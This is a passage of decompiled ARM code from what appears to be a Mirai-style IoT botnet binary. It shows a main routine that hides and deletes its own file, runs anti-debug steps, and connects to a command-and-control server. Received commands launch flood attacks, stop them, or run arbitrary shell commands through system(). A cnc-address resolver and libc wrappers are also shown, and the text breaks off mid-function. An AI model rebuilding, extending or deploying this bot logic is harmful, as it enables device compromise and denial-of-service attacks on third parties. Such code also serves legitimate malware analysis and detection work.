        if (__stream_00 == (FILE *)0x0) {
          fclose(__stream);
        }
        else {
          iVar8 = 0;
          while (pcVar3 = fgets(acStack_106c,0x1000,__stream), pcVar3 != (char *)0x0) {
            pcVar3 = strstr(acStack_106c,DAT_0000e464);
            if (((((pcVar3 == (char *)0x0) &&
                  (pcVar3 = strstr(acStack_106c,DAT_0000e454), pcVar3 == (char *)0x0)) &&
                 (pcVar3 = strstr(acStack_106c,DAT_0000e478), pcVar3 == (char *)0x0)) &&
                (pcVar3 = strstr(acStack_106c,DAT_0000e47c), pcVar3 == (char *)0x0)) &&
               (((pcVar3 = strstr(acStack_106c,DAT_0000e480), pcVar3 == (char *)0x0 ||
                 (pcVar3 = strstr(acStack_106c,DAT_0000e484), pcVar3 == (char *)0x0)) &&
                ((pcVar3 = strstr(acStack_106c,DAT_0000e488), pcVar3 == (char *)0x0 ||
                 (pcVar3 = strstr(acStack_106c,DAT_0000e484), pcVar3 == (char *)0x0)))))) {
              fputs(acStack_106c,__stream_00);
              iVar8 = iVar8 + 1;
            }
          }
          fclose(__stream);
          fclose(__stream_00);
          if ((iVar8 == 0) && (pcVar3 = strstr(pcVar2,DAT_0000e468), pcVar3 == (char *)0x0)) {
            unlink(acStack_20d4);
          }
          else {
            rename(acStack_20d4,pcVar2);
          }
        }
      }
      ppcVar7 = ppcVar7 + 1;
      pcVar2 = *ppcVar7;
    }
    system(DAT_0000e46c);
  }
  if (*DAT_0000e470 != -1) {
    close(*DAT_0000e470);
  }
  if (*DAT_0000e474 != -1) {
    close(*DAT_0000e474);
  }
  *puVar1 = 1;
  _Var4 = getpgid(0);
  _Var5 = getpid();
  if (_Var4 == _Var5) {
    kill(0,0xf);
  }
  else {
    _Var4 = getpid();
    kill(_Var4,0xf);
  }
  _exit(0);
}

// ---- resolve_cnc_addr @ 0000e48c ----

void resolve_cnc_addr(void)

{
  int iVar1;
  
  table_unlock_val(1);
  iVar1 = table_retrieve_val(1,0);
  if (iVar1 == 0) {
    table_lock_val(1);
  }
  else {
    memcpy(DAT_0000e4f0,iVar1,4);
    table_lock_val(1);
    *(undefined2 *)(DAT_0000e4f4 + 2) = 0x2110;
  }
  return;
}

// ---- main @ 0000e598 ----
undefined4 main(int param_1,undefined4 *param_2)

{
  sockaddr *psVar1;
  undefined1 *puVar2;
  undefined4 *puVar3;
  uint *puVar4;
  uint *puVar5;
  byte bVar6;
  undefined2 uVar7;
  size_t sVar8;
  size_t sVar9;
  undefined4 uVar10;
  __pid_t _Var11;
  uint uVar12;
  uint uVar13;
  ssize_t sVar14;
  int *piVar15;
  int iVar16;
  int iVar17;
  char cVar18;
  char *pcVar19;
  undefined4 uVar20;
  int local_1e00;
  char acStack_1df8 [4095];
  undefined1 auStack_df9 [1025];
  byte local_9f8;
  undefined1 local_9f7 [1023];
  undefined1 auStack_5f8 [1024];
  fd_set local_1f8;
  fd_set local_178;
  undefined1 auStack_f6 [4];
  byte local_f2;
  char local_f1 [33];
  undefined4 local_d0;
  uint local_cc;
  undefined4 local_c8;
  in_addr_t local_c4;
  undefined4 local_c0;
  undefined4 local_bc;
  undefined4 local_b8;
  undefined4 local_b4;
  undefined4 local_b0;
  iovec local_ac;
  byte *local_a4;
  undefined4 local_a0;
  char *local_9c;
  uint local_98;
  undefined1 auStack_8c [32];
  undefined4 local_6c;
  undefined1 local_68;
  undefined1 local_67;
  void *local_64;
  undefined1 local_60;
  int local_5c;
  sockaddr local_58;
  timeval local_48;
  timeval tStack_40;
  uint local_38;
  socklen_t local_34;
  socklen_t local_30;
  ushort local_2a [3];
  
  puVar2 = DAT_0000f354;
  *DAT_0000f354 = 0;
  if (param_1 < 1) {
    defend_binary();
    antidebug();
    goto LAB_0000e648;
  }
  pcVar19 = (char *)*param_2;
  if (pcVar19 != (char *)0x0) {
    sVar8 = strlen(pcVar19);
    if (*pcVar19 == '/') {
LAB_0000e738:
      if (sVar8 < 0x1000) {
        memcpy(puVar2,pcVar19,sVar8 + 1);
        goto LAB_0000e618;
      }
    }
    else {
      pcVar19 = getcwd(acStack_1df8,0x1000);
      if (pcVar19 == (char *)0x0) {
        pcVar19 = (char *)*param_2;
        goto LAB_0000e738;
      }
      sVar9 = strlen(acStack_1df8);
      if (sVar8 + sVar9 + 2 < 0x1001) {
        memcpy(puVar2,acStack_1df8,sVar9);
        puVar2[sVar9] = 0x2f;
        memcpy(puVar2 + sVar9 + 1,*param_2,sVar8 + 1);
      }
LAB_0000e618:
      if (sVar8 < 5) goto LAB_0000e634;
      pcVar19 = (char *)*param_2;
    }
    memcpy(pcVar19,DAT_0000f358,6);
  }
LAB_0000e634:
  defend_binary();
  antidebug();
  if ((char *)*param_2 != (char *)0x0) {
    unlink((char *)*param_2);
  }
LAB_0000e648:
  sigemptyset((sigset_t *)&tStack_40);
  sigaddset((sigset_t *)&tStack_40,2);
  sigaddset((sigset_t *)&tStack_40,3);
  sigprocmask(0,(sigset_t *)&tStack_40,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,DAT_0000f35c);
  uVar10 = util_local_addr();
  puVar3 = DAT_0000f368;
  psVar1 = DAT_0000f360;
  *(undefined4 *)(DAT_0000f360->sa_data + 2) = DAT_0000f364;
  psVar1->sa_family = 2;
  *puVar3 = uVar10;
  psVar1->sa_data[0] = '\0';
  psVar1->sa_data[1] = '\x16';
  table_init();
  rand_init();
  *DAT_0000f370 = DAT_0000f36c;
  util_zero(auStack_8c,0x20);
  util_strcpy(auStack_8c,DAT_0000f374);
  if ((param_1 == 2) && (iVar17 = util_strlen(param_2[1]), iVar17 < 0x20)) {
    util_strcpy(auStack_8c,param_2[1]);
    uVar20 = param_2[1];
    uVar10 = util_strlen(uVar20);
    util_zero(uVar20,uVar10);
  }
  prctl(0xf,DAT_0000f358);
  signal(0x11,(__sighandler_t)0x1);
  _Var11 = fork();
  if (0 < _Var11) {
    return 0;
  }
  setsid();
  close(0);
  close(1);
  close(2);
  flush();
  prctl(0x24,1);
  attack_init();
  killer_init();
  arm_stop_signal();
  defend_binary();
  antidebug();
  chdir(DAT_0000f378);
  puVar4 = DAT_0000f37c;
  local_1e00 = 0;
LAB_0000e7c4:
  do {
    do {
      local_178.fds_bits[0] = 0;
      iVar17 = 4;
      do {
        iVar16 = iVar17;
        *(undefined4 *)((int)local_178.fds_bits + iVar16) = 0;
        iVar17 = iVar16 + 4;
      } while (iVar16 + 4 != 0x80);
      local_1f8.fds_bits[0] = 0;
      iVar16 = iVar16 + -0x78;
      do {
        *(undefined4 *)((int)local_1f8.fds_bits + iVar16) = 0;
        iVar16 = iVar16 + 4;
      } while (iVar16 != 0x80);
      if (*DAT_0000f380 != 0) {
        bot_exit_clean(0);
      }
      piVar15 = DAT_0000f388;
      if (*DAT_0000f384 != 0xffffffff) {
        iVar17 = *DAT_0000f388;
        *DAT_0000f388 = iVar17 + -1;
        if (iVar17 < 1) {
          iVar17 = socket(2,1,0);
          if (iVar17 != -1) {
            local_58.sa_data[10] = '\0';
            local_58.sa_data[0xb] = '\0';
            local_58.sa_data[0xc] = '\0';
            local_58.sa_data[0xd] = '\0';
            builtin_strncpy(local_58.sa_data,"15\x7f",4);
            local_58.sa_data[4] = '\0';
            local_58.sa_data[5] = '\x01';
            local_58.sa_data[6] = '\0';
            local_58.sa_data[7] = '\0';
            local_58.sa_data[8] = '\0';
            local_58.sa_data[9] = '\0';
            local_58.sa_family = 2;
            iVar16 = connect(iVar17,&local_58,0x10);
            if (iVar16 == 0) {
              close(iVar17);
              bot_exit_clean(0);
            }
            close(iVar17);
          }
          *piVar15 = 10;
        }
        uVar12 = *DAT_0000f384 >> 5;
        local_178.fds_bits[uVar12] = local_178.fds_bits[uVar12] | 1 << (*DAT_0000f384 & 0x1f);
      }
      puVar5 = DAT_0000f37c;
      uVar12 = *puVar4;
      if (uVar12 == 0xffffffff) {
        uVar12 = socket(2,1,0);
        *puVar5 = uVar12;
        if (uVar12 != 0xffffffff) {
          uVar13 = fcntl(uVar12,3,0);
          fcntl(uVar12,4,uVar13 | 0x800);
          pcVar19 = DAT_0000f38c;
          (*(code *)*DAT_0000f370)();
          psVar1 = DAT_0000f360;
          uVar12 = *puVar5;
          *pcVar19 = '\x01';
          connect(uVar12,psVar1,0x10);
          uVar12 = *puVar5;
          if (uVar12 != 0xffffffff) goto LAB_0000e880;
        }
      }
      else {
LAB_0000e880:
        if (*DAT_0000f38c == '\0') {
          local_178.fds_bits[uVar12 >> 5] = local_178.fds_bits[uVar12 >> 5] | 1 << (uVar12 & 0x1f);
        }
        else {
          local_1f8.fds_bits[uVar12 >> 5] = local_1f8.fds_bits[uVar12 >> 5] | 1 << (uVar12 & 0x1f);
        }
      }
      uVar12 = *DAT_0000f384;
      if ((int)*DAT_0000f384 < (int)*puVar4) {
        uVar12 = *puVar4;
      }
      local_48.tv_sec = 10;
      local_48.tv_usec = 0;
      iVar17 = select((uVar12 | (int)uVar12 >> 0x1f) + 1,&local_178,&local_1f8,(fd_set *)0x0,
                      &local_48);
      puVar5 = DAT_0000f37c;
    } while (iVar17 == -1);
    if (iVar17 == 0) {
      local_2a[0] = 0;
      if (((*DAT_0000f37c != 0xffffffff) &&
          (iVar17 = local_1e00 +
                    ((int)((ulonglong)((longlong)DAT_0000f390 * (longlong)local_1e00) >> 0x20) -
                    (local_1e00 >> 0x1f)) * -3, local_1e00 = local_1e00 + 1, iVar17 == 0)) &&
         (sVar14 = send(*DAT_0000f37c,local_2a,2,0x4000), sVar14 == -1)) {
        uVar12 = *puVar5;
        if (uVar12 != 0xffffffff) {
          close(uVar12);
        }
        pcVar19 = DAT_0000f38c;
        *puVar5 = 0xffffffff;
        *pcVar19 = '\0';
        sleep(1);
      }
    }
    uVar12 = *DAT_0000f384;
    if ((uVar12 != 0xffffffff) && ((local_178.fds_bits[uVar12 >> 5] >> (uVar12 & 0x1f) & 1U) != 0))
    {
      local_30 = 0x10;
      iVar17 = accept(uVar12,&local_58,&local_30);
      if (iVar17 != -1) {
        close(iVar17);
      }
      bot_exit_clean(0);
    }
    pcVar19 = DAT_0000f38c;
    puVar5 = DAT_0000f37c;
    if (*DAT_0000f38c == '\0') {
      uVar12 = *puVar4;
      if ((uVar12 != 0xffffffff) && ((local_178.fds_bits[uVar12 >> 5] >> (uVar12 & 0x1f) & 1U) != 0)
         ) {
        sVar14 = recv(uVar12,local_2a,2,0x4100);
        if (sVar14 == -1) {
          piVar15 = __errno_location();
          if (*piVar15 != 4 && *piVar15 != 0xb) {
LAB_0000eab0:
            if (*puVar4 != 0xffffffff) {
              close(*puVar4);
            }
            *DAT_0000f37c = 0xffffffff;
            *DAT_0000f38c = '\0';
            sleep(1);
          }
        }
        else {
          if (sVar14 != 2) goto LAB_0000eab0;
          uVar12 = (uint)(local_2a[0] >> 8) | (local_2a[0] & 0xff) << 8;
          if (uVar12 != 0) {
            if (uVar12 < 0x401) {
              uVar13 = 0;
              do {
                sVar14 = recv(*puVar4,auStack_5f8 + uVar13,uVar12 - uVar13,0x4100);
                puVar5 = DAT_0000f37c;
                if (sVar14 < 1) goto LAB_0000eeac;
                uVar13 = uVar13 + sVar14;
              } while (uVar13 < uVar12);
              if (uVar13 == uVar12) {
                memcpy(&local_9f8,auStack_5f8,uVar13);
                if ((uVar13 == 5) && (local_9f8 == 1)) {
                  local_38 = (uint)local_9f8;
                  iVar17 = socket(2,3,0xff);
                  if (-1 < iVar17) {
                    setsockopt(iVar17,0,3,&local_38,4);
                    local_cc = 0;
                    local_c8 = 0;
                    local_c4 = 0;
                    local_c0 = 0;
                    local_bc = 0;
                    local_b8 = 0;
                    local_b4 = 0;
                    local_b0 = 0;
                    local_d0 = 0x24000045;
                    _Var11 = getpid();
                    local_c8 = CONCAT22(local_c8._2_2_,0x1140);
                    local_cc = (uint)(ushort)((ushort)((uint)(_Var11 << 0x10) >> 8) |
                                             (ushort)(byte)((uint)_Var11 >> 8));
                    local_c4 = inet_addr(DAT_0000f3a0);
                    local_c0 = *(undefined4 *)(DAT_0000f360->sa_data + 2);
                    local_c8 = local_c8 & 0xffff;
                    uVar7 = checksum_generic(&local_d0,0x14);
                    local_c8 = CONCAT22(uVar7,(undefined2)local_c8);
                    iVar16 = rand_next();
                    local_b4 = 0x30465053;
                    local_b8 = 0x1000;
                    local_bc = CONCAT22(*(undefined2 *)DAT_0000f360->sa_data,
                                        (ushort)((uint)(iVar16 << 0x10) >> 8) |
                                        (ushort)(byte)((uint)iVar16 >> 8));
                    uVar7 = checksum_tcpudp(&local_d0,&local_bc,0x1000,0x10);
                    local_b8 = CONCAT22(uVar7,(undefined2)local_b8);
                    sendto(iVar17,&local_d0,0x24,0x4000,DAT_0000f360,0x10);
                    close(iVar17);
                  }
                }
                else if (local_9f8 == 3) {
                  attack_stop_all();
                  attack_kill_workers();
                  *DAT_0000f39c = 0;
                }
                else if (local_9f8 == 4) {
                  bot_exit_clean(1);
                }
                else if ((uVar12 == 1) || (local_9f8 != 2)) {
                  iVar17 = attack_parse(&local_9f8,uVar13,&local_6c);
                  if (iVar17 == 0) {
                    attack_start(local_6c,local_68,local_67,local_64,local_60,local_5c);
                    free(local_64);
                    if (local_5c != 0) {
                      free_opts(local_5c,local_60);
                    }
                  }
                }
                else {
                  memcpy(auStack_df9 + 1,local_9f7,uVar12 - 1);
                  auStack_df9[uVar12] = 0;
                  _Var11 = fork();
                  if (_Var11 == 0) {
                    if (*puVar4 != 0xffffffff) {
                      close(*puVar4);
                    }
                    if (*DAT_0000f384 != 0xffffffff) {
                      close(*DAT_0000f384);
                    }
                    system(auStack_df9 + 1);
                    exit(0);
                  }
                }
              }
              else {
LAB_0000eeac:
                if (*DAT_0000f37c != 0xffffffff) {
                  close(*DAT_0000f37c);
                }
                pcVar19 = DAT_0000f38c;
                *puVar5 = 0xffffffff;
                *pcVar19 = '\0';
                sleep(1);
              }
            }
            else {
              do {
                sVar8 = uVar12;
                if (0x400 < uVar12) {
                  sVar8 = 0x400;
                }
                sVar14 = recv(*puVar4,&local_9f8,sVar8,0x4100);
                puVar5 = DAT_0000f37c;
                if (sVar14 < 1) {
                  if (*DAT_0000f37c != 0xffffffff) {
                    close(*DAT_0000f37c);
                  }
                  pcVar19 = DAT_0000f38c;
                  *puVar5 = 0xffffffff;
                  *pcVar19 = '\0';
                  sleep(1);
                  break;
                }
                uVar12 = uVar12 - sVar14;
              } while (uVar12 != 0);
            }
          }
        }
      }
      goto LAB_0000e7c4;
    }
    uVar12 = *puVar4;
    if ((local_1f8.fds_bits[uVar12 >> 5] >> (uVar12 & 0x1f) & 1U) == 0) {
      *DAT_0000f38c = '\0';
      if (uVar12 != 0xffffffff) {
        close(uVar12);
      }
      *puVar5 = 0xffffffff;
      *pcVar19 = '\0';
      sleep(1);
    }
    else {
      *DAT_0000f38c = '\0';
      local_30 = 0;
      local_34 = 4;
      getsockopt(uVar12,1,4,&local_30,&local_34);
      if (local_30 == 0) {
        bVar6 = util_strlen(auStack_8c);
        uVar12 = (uint)bVar6;
        uVar10 = util_local_addr();
        *DAT_0000f368 = uVar10;
        iVar17 = socket(2,3,0xff);
        cVar18 = '\0';
        if (-1 < iVar17) {
          local_38 = 1;
          uVar13 = setsockopt(iVar17,0,3,&local_38,4);
          cVar18 = '\x01' - (char)uVar13;
          if (1 < uVar13) {
            cVar18 = '\0';
          }
          close(iVar17);
        }
        util_memcpy(auStack_f6,DAT_0000f398,4);
        local_f2 = bVar6;
        if (uVar12 == 0) {
          iVar16 = 2;
          iVar17 = 3;
          local_f1[0] = cVar18;
        }
        else {
          util_memcpy(local_f1,auStack_8c,uVar12);
          local_f1[uVar12] = cVar18;
          iVar17 = 4;
          iVar16 = 3;
          local_9c = local_f1;
          local_98 = uVar12;
        }
        local_a4 = &local_f2;
        local_a0 = 1;
        local_ac.iov_len = 4;
        uVar13 = *puVar4;
        (&local_ac)[iVar16].iov_base = local_f1 + uVar12;
        (&local_ac)[iVar16].iov_len = 1;
        local_ac.iov_base = auStack_f6;
        sVar14 = writev(uVar13,&local_ac,iVar17);
        puVar5 = DAT_0000f37c;
        if (sVar14 < 0) {
          if (*DAT_0000f37c != 0xffffffff) {
            close(*DAT_0000f37c);
          }
          pcVar19 = DAT_0000f38c;
          *puVar5 = 0xffffffff;
          *pcVar19 = '\0';
          sleep(1);
        }
      }
      else {
        close(*puVar5);
        *puVar5 = 0xffffffff;
        uVar12 = rand_next();
        sleep(uVar12 + (uint)((ulonglong)uVar12 * (ulonglong)DAT_0000f394 >> 0x23) * -10 + 1);
      }
    }
  } while( true );
}

// ---- fork @ 0000feb8 ----
__pid_t fork(void)

{
  __pid_t _Var1;
  
  _Var1 = __libc_fork();
  return _Var1;
}

// ---- __pthread_unregister_cancel @ 0001003c ----

void __pthread_unregister_cancel(__pthread_unwind_buf_t *__buf)

{
  int iVar1;
  undefined4 extraout_r3;
  
  iVar1 = __aeabi_read_tp();
  *(undefined4 *)(iVar1 + -0x410) = extraout_r3;
  return;
}

// ---- __pthread_register_cancel @ 00010054 ----

void __pthread_register_cancel(__pthread_unwind_buf_t *__buf)

{
  int iVar1;
  undefined4 in_r1;
  int extraout_r2;
  
  iVar1 = __aeabi_read_tp(__buf,in_r1,__buf);
  *(undefined4 *)(extraout_r2 + 0x108) = *(undefined4 *)(iVar1 + -0x410);
  *(undefined4 *)(extraout_r2 + 0x10c) = *(undefined4 *)(iVar1 + -0x414);
  *(int *)(iVar1 + -0x410) = extraout_r2;
  return;
}

// ---- execve @ 0001674c ----

int execve(char *__path,char **__argv,char **__envp)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if ((char *)0xfffff000 < __path) {
    iVar1 = __aeabi_read_tp(__path,__argv,__path,DAT_00016788);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x16778)) = -extraout_r2;
    __path = (char *)0xffffffff;
  }
  return (int)__path;
}

// ---- kill @ 00016978 ----

int kill(__pid_t __pid,int __sig)

{
  int iVar1;
  undefined4 extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < (uint)__pid) {
    iVar1 = __aeabi_read_tp(__pid,__sig,-__pid,*(undefined4 *)(DAT_000169ac + 0x1699c));
    *(undefined4 *)(iVar1 + extraout_r3) = extraout_r2;
    __pid = -1;
  }
  return __pid;
}

// ---- __sys_connect @ 0001a504 ----

uint __sys_connect(uint param_1,undefined4 param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = __aeabi_read_tp(param_1,param_2,param_1,DAT_0001a544);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1a530)) = -extraout_r2;
    param_1 = 0xffffffff;
  }
  return param_1;
}

// ---- connect @ 0001a548 ----

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  undefined4 uVar2;
  
  if (*(int *)(DAT_0001a5b4 + 0x1a55c + DAT_0001a5b8) == 0) {
    iVar1 = __sys_connect();
    return iVar1;
  }
  uVar2 = __libc_enable_asynccancel();
  iVar1 = __sys_connect(__fd,__addr,__len);
  __libc_disable_asynccancel(uVar2);
  return iVar1;
}

// ---- __sys_sendto @ 0001a7b0 ----

uint __sys_sendto(uint param_1,undefined4 param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = __aeabi_read_tp(param_1,param_2,param_1,DAT_0001a7f8);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1a7e4)) = -extraout_r2;
    param_1 = 0xffffffff;
  }
  return param_1;
}

// ---- sendto @ 0001a7fc ----

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  undefined4 uVar2;
  
  if (*(int *)(DAT_0001a87c + 0x1a810 + DAT_0001a880) == 0) {
    sVar1 = __sys_sendto();
    return sVar1;
  }
  uVar2 = __libc_enable_asynccancel();
  sVar1 = __sys_sendto(__fd,__buf,__n,__flags,__addr,__addr_len);
  __libc_disable_asynccancel(uVar2);
  return sVar1;
}

// ---- socket @ 0001a8cc ----

int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < (uint)__domain) {
    iVar1 = __aeabi_read_tp(__domain,__type,__domain,DAT_0001a90c);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1a8f8)) = -extraout_r2;
    __domain = -1;
  }
  return __domain;
}

// ---- __libc_fork @ 0001cb1c ----

uint __libc_fork(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  uint *puVar3;
  uint *puVar4;
  undefined4 uVar5;
  undefined4 extraout_r1;
  uint *extraout_r2;
  uint *extraout_r2_00;
  int *piVar6;
  int *extraout_r2_01;
  int extraout_r2_02;
  uint *extraout_r2_03;
  uint *extraout_r2_04;
  uint uVar7;
  int iVar8;
  int extraout_r3;
  uint uVar9;
  uint uVar10;
  undefined1 *puVar11;
  undefined4 *puVar12;
  int *piVar13;
  int *piVar14;
  int iVar15;
  undefined4 *puVar16;
  undefined1 *puVar17;
  bool bVar19;
  undefined8 uVar20;
  ulonglong uVar21;
  int local_58 [5];
  undefined4 uStack_44;
  undefined4 uStack_40;
  undefined4 local_3c;
  undefined4 uStack_38;
  undefined4 uStack_34;
  undefined1 *puVar18;
  
  iVar2 = DAT_0001cec4;
  uVar20 = CONCAT44(param_2,param_1);
  iVar15 = DAT_0001cec0 + 0x1cb3c;
  do {
    do {
      piVar14 = *(int **)(iVar15 + iVar2);
      if (piVar14 == (int *)0x0) {
        piVar13 = (int *)0x0;
        goto LAB_0001cc1c;
      }
      uVar5 = (*(code *)&SUB_ffff0fa0)((int)uVar20,(int)((ulonglong)uVar20 >> 0x20));
      uVar7 = piVar14[5];
      uVar20 = CONCAT44(uVar7 + 1,uVar5);
    } while (uVar7 == 0);
    puVar3 = (uint *)(*(int *)(iVar15 + iVar2) + 0x14);
    do {
      uVar9 = *puVar3;
      bVar19 = uVar7 <= uVar9;
      if (uVar9 != uVar7) break;
      uVar20 = (*(code *)&SUB_ffff0fc0)(uVar7);
      puVar3 = extraout_r2;
      uVar9 = uVar7;
    } while (!bVar19);
  } while (uVar9 != uVar7);
  puVar11 = (undefined1 *)0x0;
  piVar6 = local_58 + 4;
  while( true ) {
    uVar5 = (undefined4)uVar20;
    if ((code *)piVar14[1] != (code *)0x0) {
      uVar5 = (*(code *)piVar14[1])(uVar5,(int)((ulonglong)uVar20 >> 0x20));
    }
    puVar17 = (undefined1 *)((int)piVar6 + -0x10);
    puVar18 = (undefined1 *)((int)piVar6 + -0x10);
    piVar13 = (int *)((int)piVar6 + -0x10);
    *(int **)((int)piVar6 + -0x10) = piVar14;
    piVar14 = (int *)*piVar14;
    *(undefined1 **)((int)piVar6 + -0xc) = puVar11;
    if (piVar14 == (int *)0x0) break;
    do {
      uVar7 = piVar14[5];
      uVar20 = CONCAT44(uVar7 + 1,uVar5);
      puVar3 = (uint *)(piVar14 + 5);
      do {
        uVar9 = *puVar3;
        bVar19 = uVar7 <= uVar9;
        if (uVar9 != uVar7) break;
        uVar20 = (*(code *)&SUB_ffff0fc0)(uVar7);
        puVar3 = extraout_r2_00;
        uVar9 = uVar7;
      } while (!bVar19);
      uVar5 = (undefined4)uVar20;
      puVar11 = puVar18;
      piVar6 = (int *)puVar17;
    } while (uVar9 != uVar7);
  }
LAB_0001cc1c:
  piVar14 = *(int **)(iVar15 + DAT_0001cec8);
  iVar2 = __aeabi_read_tp();
  if (piVar14[2] != iVar2 + -0x490) {
    uVar5 = 1;
    piVar6 = piVar14;
    do {
      iVar8 = *piVar6;
      bVar19 = true;
      if (iVar8 != 0) goto LAB_0001cc68;
      (*(code *)&SUB_ffff0fc0)(0,uVar5);
      uVar5 = extraout_r1;
      piVar6 = extraout_r2_01;
    } while (!bVar19);
    iVar8 = 0;
LAB_0001cc68:
    if (iVar8 != 0) {
      __lll_lock_wait_private(piVar14);
    }
    piVar14[2] = iVar2 + -0x490;
  }
  *(int *)(*(int *)(iVar15 + DAT_0001cec8) + 4) = *(int *)(*(int *)(iVar15 + DAT_0001cec8) + 4) + 1;
  iVar8 = *(int *)(iVar2 + -0x424);
  uVar5 = 0;
  *(int *)(iVar2 + -0x424) = -iVar8;
  software_interrupt(0);
  if (DAT_0001cecc < 0xfffff001) {
    uVar7 = DAT_0001cecc;
    if (DAT_0001cecc == 0) {
      piVar14 = *(int **)(iVar15 + DAT_0001ced4);
      if (piVar14 != (int *)0x0) {
        *piVar14 = *piVar14 + 4;
      }
      iVar8 = **(int **)(iVar15 + DAT_0001ced8);
      puVar12 = (undefined4 *)(iVar15 + DAT_0001cedc);
      *(undefined4 *)(iVar2 + -0x424) = *(undefined4 *)(iVar2 + -0x428);
      for (; iVar8 != 0; iVar8 = *(int *)(iVar8 + 0x20)) {
        uStack_44 = puVar12[1];
        uStack_40 = puVar12[2];
        local_58[4] = *puVar12;
        *(undefined4 *)(iVar8 + 0x38) = *puVar12;
        *(undefined4 *)(iVar8 + 0x3c) = uStack_44;
        *(undefined4 *)(iVar8 + 0x40) = uStack_40;
      }
      puVar12 = (undefined4 *)(iVar15 + DAT_0001cee0);
      uStack_38 = puVar12[1];
      uStack_34 = puVar12[2];
      local_3c = *puVar12;
      puVar16 = *(undefined4 **)(iVar15 + DAT_0001cec8);
      *puVar16 = *puVar12;
      puVar16[1] = uStack_38;
      puVar16[2] = uStack_34;
      while (piVar13 != (int *)0x0) {
        if (*(code **)(*piVar13 + 0xc) != (code *)0x0) {
          (**(code **)(*piVar13 + 0xc))();
        }
        iVar2 = *piVar13;
        piVar13 = (int *)piVar13[1];
        *(undefined4 *)(iVar2 + 0x14) = 1;
      }
      *(undefined4 *)(iVar15 + DAT_0001cee4) = 0;
      return 0;
    }
  }
  else {
    uVar20 = __aeabi_read_tp(DAT_0001cecc,0,DAT_0001cecc,DAT_0001ced0);
    uVar5 = (undefined4)((ulonglong)uVar20 >> 0x20);
    *(int *)((int)uVar20 + *(int *)(extraout_r3 + 0x1ccd0)) = -extraout_r2_02;
    uVar7 = 0xffffffff;
  }
  iVar1 = DAT_0001cec8;
  *(int *)(iVar2 + -0x424) = iVar8;
  puVar3 = *(uint **)(iVar15 + iVar1);
  uVar21 = CONCAT44(uVar5,puVar3);
  uVar9 = puVar3[1];
  puVar3[1] = uVar9 - 1;
  if (uVar9 - 1 == 0) {
    puVar3[2] = 0;
    puVar4 = puVar3;
    do {
      uVar9 = *puVar3;
      uVar21 = ZEXT48(puVar4);
      puVar4 = puVar3;
      do {
        uVar10 = *puVar4;
        bVar19 = uVar9 <= uVar10;
        if (uVar10 != uVar9) break;
        uVar21 = (*(code *)&SUB_ffff0fc0)(uVar9,(int)(uVar21 >> 0x20));
        puVar4 = extraout_r2_03;
        uVar10 = uVar9;
      } while (!bVar19);
      puVar4 = (uint *)uVar21;
    } while (uVar10 != uVar9);
    if (1 < (int)uVar10) {
      uVar21 = CONCAT44((int)(uVar21 >> 0x20) + 0x81,puVar3);
      software_interrupt(0);
    }
  }
  do {
    uVar5 = (undefined4)uVar21;
    if (piVar13 == (int *)0x0) {
      return uVar7;
    }
    if (*(code **)(*piVar13 + 8) != (code *)0x0) {
      uVar5 = (**(code **)(*piVar13 + 8))(uVar5,(int)(uVar21 >> 0x20));
    }
    iVar2 = *piVar13;
    do {
      uVar9 = *(uint *)(iVar2 + 0x14);
      uVar21 = CONCAT44(uVar9 - 1,uVar5);
      puVar3 = (uint *)(iVar2 + 0x14);
      do {
        uVar10 = *puVar3;
        bVar19 = uVar9 <= uVar10;
        if (uVar10 != uVar9) break;
        uVar21 = (*(code *)&SUB_ffff0fc0)(uVar9);
        puVar3 = extraout_r2_04;
        uVar10 = uVar9;
      } while (!bVar19);
      uVar5 = (undefined4)uVar21;
    } while (uVar10 != uVar9);
    if (uVar10 == 1) {
      iVar2 = *piVar13;
      uVar21 = CONCAT44(iVar2,uVar5);
      if (*(int *)(iVar2 + 0x18) != 0) {
        uVar21 = CONCAT44(0x81,*(undefined4 *)(iVar2 + 0x14));
        software_interrupt(0);
      }
    }
    piVar13 = (int *)piVar13[1];
  } while( true );
}

// ---- __linkin_atfork @ 0001cf2c ----

void __linkin_atfork(uint *param_1)

{
  int iVar1;
  uint *puVar2;
  uint *extraout_r1;
  uint *puVar3;
  uint *extraout_r2;
  uint uVar4;
  uint uVar5;
  int iVar6;
  uint *puVar7;
  bool bVar8;
  
  iVar1 = DAT_0001cf8c;
  iVar6 = DAT_0001cf88 + 0x1cf40;
  puVar7 = (uint *)(iVar6 + DAT_0001cf8c);
  do {
    uVar5 = *(uint *)(iVar6 + iVar1);
    *param_1 = uVar5;
    puVar2 = param_1;
    puVar3 = puVar7;
    do {
      uVar4 = *puVar3;
      bVar8 = uVar5 <= uVar4;
      if (uVar4 != uVar5) break;
      (*(code *)&SUB_ffff0fc0)(uVar5,puVar2);
      puVar2 = extraout_r1;
      puVar3 = extraout_r2;
      uVar4 = uVar5;
    } while (!bVar8);
    if (uVar4 == uVar5) {
      return;
    }
  } while( true );
}

// ---- __register_atfork @ 0001cf90 ----

undefined4
__register_atfork(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  int *piVar2;
  int *extraout_r2;
  uint uVar3;
  uint *puVar4;
  uint *extraout_r2_00;
  int iVar5;
  uint uVar6;
  int *piVar7;
  undefined4 *puVar8;
  int iVar9;
  undefined4 *puVar10;
  uint *puVar11;
  bool bVar12;
  
